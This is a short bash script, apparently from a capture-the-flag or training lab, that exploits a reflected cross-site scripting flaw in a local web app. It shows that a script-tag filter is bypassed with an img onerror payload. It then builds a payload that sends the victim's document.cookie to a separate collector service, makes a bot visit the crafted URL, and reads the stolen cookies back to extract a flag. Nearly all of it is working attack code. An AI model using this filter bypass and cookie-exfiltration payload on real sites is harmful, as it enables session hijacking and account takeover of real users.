#!/usr/bin/env bash
# 12 Reflected XSS from a Kali terminal: <script> is stripped, an <img onerror> is not.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
curl -s -X POST $A/reset >/dev/null
curl -s -G $T/search --data-urlencode 'q=<script>alert(1)</script>' | grep -o 'results for.\{0,60\}' | head -1
curl -s -G $T/search --data-urlencode 'q=<img src=x onerror=alert(1)>' | grep -o '<img src=x onerror=alert(1)>' | head -1
payload="<img src=x onerror=\"location='$A/collect?c='+encodeURIComponent(document.cookie)\">"
curl -s -G $T/bot/visit --data-urlencode demo=12 --data-urlencode "url=$T/search?q=$(jq -rn --arg p "$payload" '$p|@uri')" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w12
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w12 | head -1)"
